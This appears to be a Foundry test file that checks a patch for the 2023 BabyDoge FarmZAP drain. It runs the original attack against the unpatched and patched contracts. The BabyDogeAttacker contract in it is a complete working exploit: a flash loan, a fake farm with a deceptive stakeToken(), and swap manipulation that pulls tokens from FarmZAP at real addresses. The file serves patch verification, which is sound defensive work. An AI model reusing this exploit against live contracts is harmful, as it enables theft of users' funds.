// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the BabyDoge FarmZAP drain (May 2023).
//
// The fix (patch/fix.diff): buyTokensAndDepositOnBehalf and
// buyLpTokensAndDepositOnBehalf require isAllowedFarm[farm] before they move
// tokens. The deployer (a constant — an etch does not re-run the constructor)
// registers farms with setAllowedFarm. The patched runtime in
// patch/runtime/<address>.hex is the patched source compiled with the on-chain
// contract's compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the code the EVM
// Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-05-BabyDogeCoin_exp -vv

interface IFarm {
    function depositOnBehalf(uint256 amount, address account) external;
    function stakeToken() external returns (address);
}

interface IFarmZAP {
    function buyTokensAndDepositOnBehalf(
        IFarm farm,
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path
    ) external payable returns (uint256);

    function buyLpTokensAndDepositOnBehalf(
        IFarm farm,
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path0,
        address[] calldata path1
    ) external payable returns (uint256);

    function setAllowedFarm(address farm, bool allowed) external;
    function isAllowedFarm(address farm) external view returns (bool);
}

IFarmZAP constant ZAP = IFarmZAP(0x451583B6DA479eAA04366443262848e27706f762);
address constant FARM_ADMIN = 0x85d30747868a5081f53BC7B9450301e761620a4f;

/// The DeFiHackLabs attack from test/BabyDogeCoin_exp.sol, moved into its own
/// contract so it can run against both versions. depositOnBehalf is a no-op and
/// stakeToken lies, exactly as in the original test.
contract BabyDogeAttacker {
    IERC20 constant BABYDOGE = IERC20(0xc748673057861a797275CD8A068AbB95A902e8de);
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    Uni_Pair_V2 constant Pair = Uni_Pair_V2(0xc736cA3d9b1E90Af4230BD8F9626528B3D4e0Ee0);
    IAaveFlashloan constant Radiant = IAaveFlashloan(0xd50Cf00b6e600Dd036Ba8eF475677d816d6c4281);
    uint256 i;

    function run() external {
        address[] memory assets = new address[](1);
        assets[0] = address(WBNB);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 80_000 * 1e18;
        uint256[] memory modes = new uint256[](1);
        modes[0] = 0;
        Radiant.flashLoan(address(this), assets, amounts, modes, address(0), new bytes(0), 0);
    }

    function executeOperation(
        address[] calldata,
        uint256[] calldata amounts,
        uint256[] calldata premiums,
        address,
        bytes calldata
    ) external returns (bool) {
        WBNB.approve(address(Radiant), amounts[0] + premiums[0]);
        WBNB.withdraw(80_000 * 1e18);
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(BABYDOGE);
        ZAP.buyTokensAndDepositOnBehalf{value: 80_000 ether}(IFarm(address(this)), 80_000 * 1e18, 0, path);
        BABYDOGEToWBNBInPancake();
        BABYDOGE.transferFrom(address(ZAP), address(BABYDOGE), BABYDOGE.balanceOf(address(ZAP)) - 1);
        BABYDOGE.transferFrom(address(ZAP), address(this), 1);
        WBNBToBABYDOGEInPancake();
        WBNB.withdraw(0.001 ether);
        ZAP.buyTokensAndDepositOnBehalf{value: 0.001 ether}(IFarm(address(this)), 1e15, 0, path);
        BABYDOGEToWBNBInFarmZAP();
        return true;
    }

    function BABYDOGEToWBNBInPancake() internal {
        (uint256 WBNBReserve, uint256 BABYReserve,) = Pair.getReserves();
        BABYDOGE.transferFrom(address(ZAP), address(Pair), BABYReserve * 769 / 1000);
        uint256 amountIn = BABYDOGE.balanceOf(address(Pair)) - BABYReserve;
        uint256 amountOut = (9975 * amountIn * WBNBReserve) / (10_000 * BABYReserve + 9975 * amountIn);
        Pair.swap(amountOut, 0, address(this), new bytes(0));
    }

    function WBNBToBABYDOGEInPancake() internal {
        (uint256 WBNBReserve, uint256 BABYReserve,) = Pair.getReserves();
        WBNB.transfer(address(Pair), WBNBReserve * 767 / 1000);
        uint256 amountIn = WBNB.balanceOf(address(Pair)) - WBNBReserve;
        uint256 amountOut = (9975 * amountIn * BABYReserve) / (10_000 * WBNBReserve + 9975 * amountIn);
        Pair.swap(0, amountOut, address(ZAP), new bytes(0));
    }

    function BABYDOGEToWBNBInFarmZAP() internal {
        BABYDOGE.transferFrom(address(ZAP), address(this), BABYDOGE.balanceOf(address(ZAP)));
        BABYDOGE.approve(address(ZAP), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(BABYDOGE);
        path[1] = address(WBNB);
        ZAP.buyTokensAndDepositOnBehalf(IFarm(address(this)), BABYDOGE.balanceOf(address(this)), 0, path);
        WBNB.transferFrom(address(ZAP), address(this), WBNB.balanceOf(address(ZAP)));
    }

    receive() external payable {}

    function depositOnBehalf(uint256, address) external {}

    function stakeToken() external returns (address) {
        i++;
        if (i != 3) {
            return address(BABYDOGE);
        } else {
            return address(WBNB);
        }
    }
}

/// Pulls the approved stake token and records who was credited. This is the
/// behaviour a real farm's depositOnBehalf has; it is not a mainnet farm.
contract HonestFarm {
    IERC20 public immutable stake;
    address public lastAccount;
    uint256 public lastAmount;

    constructor(IERC20 token) {
        stake = token;
    }

    function stakeToken() external view returns (address) {
        return address(stake);
    }

    function depositOnBehalf(uint256 amount, address account) external {
        stake.transferFrom(msg.sender, address(this), amount);
        lastAccount = account;
        lastAmount = amount;
    }
}

contract BabyDogeCoinPatchTest is Test {
    IERC20 constant BABYDOGE = IERC20(0xc748673057861a797275CD8A068AbB95A902e8de);
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    uint256 constant ATTACK_PROFIT = 428_359_232_393_301_834_793;
    string constant PATCHED_RUNTIME = "patch/runtime/0x451583b6da479eaa04366443262848e27706f762.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 28_593_354);
        vm.label(address(ZAP), "FarmZAP");
        vm.label(address(WBNB), "WBNB");
        vm.label(address(BABYDOGE), "BABYDOGE");
        vm.label(FARM_ADMIN, "FarmZAP deployer");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(ZAP), code);
    }

    /// Control: the unpatched zap still pays the flash-loan round trip.
    function test_vulnerable_exploitProfits() public {
        BabyDogeAttacker attacker = new BabyDogeAttacker();
        uint256 zapBabyBefore = BABYDOGE.balanceOf(address(ZAP));
        uint256 zapWbnbBefore = WBNB.balanceOf(address(ZAP));
        attacker.run();
        uint256 profit = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WBNB", profit, 18);
        emit log_named_decimal_uint("vulnerable: FarmZAP BABYDOGE before", zapBabyBefore, 9);
        emit log_named_decimal_uint("vulnerable: FarmZAP BABYDOGE after", BABYDOGE.balanceOf(address(ZAP)), 9);
        emit log_named_decimal_uint("vulnerable: FarmZAP WBNB before", zapWbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: FarmZAP WBNB after", WBNB.balanceOf(address(ZAP)), 18);
        assertEq(profit, ATTACK_PROFIT, "vulnerable profit");
    }

    /// The same attack reverts on the allowlist check. FarmZAP keeps its tokens.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        BabyDogeAttacker attacker = new BabyDogeAttacker();
        uint256 zapBabyBefore = BABYDOGE.balanceOf(address(ZAP));
        uint256 zapWbnbBefore = WBNB.balanceOf(address(ZAP));
        vm.expectRevert(bytes("Farm not allowed"));
        attacker.run();
        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: FarmZAP BABYDOGE", BABYDOGE.balanceOf(address(ZAP)), 9);
        emit log_named_decimal_uint("patched: FarmZAP WBNB", WBNB.balanceOf(address(ZAP)), 18);
        assertEq(WBNB.balanceOf(address(attacker)), 0, "attacker must not keep WBNB");
        assertEq(BABYDOGE.balanceOf(address(ZAP)), zapBabyBefore, "FarmZAP BABYDOGE unchanged");
        assertEq(WBNB.balanceOf(address(ZAP)), zapWbnbBefore, "FarmZAP WBNB unchanged");
        assertFalse(ZAP.isAllowedFarm(address(attacker)), "attacker farm stays unlisted");
    }

    /// A registered farm still receives the swap output and credits the user.
    /// A caller who is not the deployer cannot register a farm, and the LP
    /// entry point rejects an unlisted farm before it swaps.
    function test_patched_allowlistedDepositCreditsUser() public {
        _applyPatch();
        HonestFarm honest = new HonestFarm(BABYDOGE);
        address alice = makeAddr("alice");

        vm.prank(alice);
        vm.expectRevert(bytes("!admin"));
        ZAP.setAllowedFarm(address(honest), true);
        assertFalse(ZAP.isAllowedFarm(address(honest)));

        vm.prank(FARM_ADMIN);
        ZAP.setAllowedFarm(address(honest), true);
        assertTrue(ZAP.isAllowedFarm(address(honest)));

        address[] memory path0 = new address[](0);
        address[] memory path1 = new address[](0);
        vm.expectRevert(bytes("Farm not allowed"));
        ZAP.buyLpTokensAndDepositOnBehalf(IFarm(address(alice)), 0, 0, path0, path1);

        uint256 zapBabyBefore = BABYDOGE.balanceOf(address(ZAP));
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(BABYDOGE);
        vm.deal(alice, 1 ether);
        vm.prank(alice);
        uint256 got = ZAP.buyTokensAndDepositOnBehalf{value: 1 ether}(IFarm(address(honest)), 1 ether, 0, path);

        emit log_named_decimal_uint("honest deposit: BABYDOGE credited", got, 9);
        emit log_named_decimal_uint("honest deposit: farm BABYDOGE", BABYDOGE.balanceOf(address(honest)), 9);
        emit log_named_decimal_uint("honest deposit: FarmZAP BABYDOGE", BABYDOGE.balanceOf(address(ZAP)), 9);

        assertGt(got, 0, "swap produced stake tokens");
        assertEq(honest.lastAccount(), alice, "deposit credited the user");
        assertEq(honest.lastAmount(), got, "farm was told to pull the bought amount");
        assertEq(BABYDOGE.balanceOf(address(honest)), got, "farm holds the bought tokens");
        assertEq(BABYDOGE.balanceOf(address(ZAP)), zapBabyBefore, "zap did not keep the output");
        assertEq(alice.balance, 0, "alice's 1 BNB was spent");
    }
}
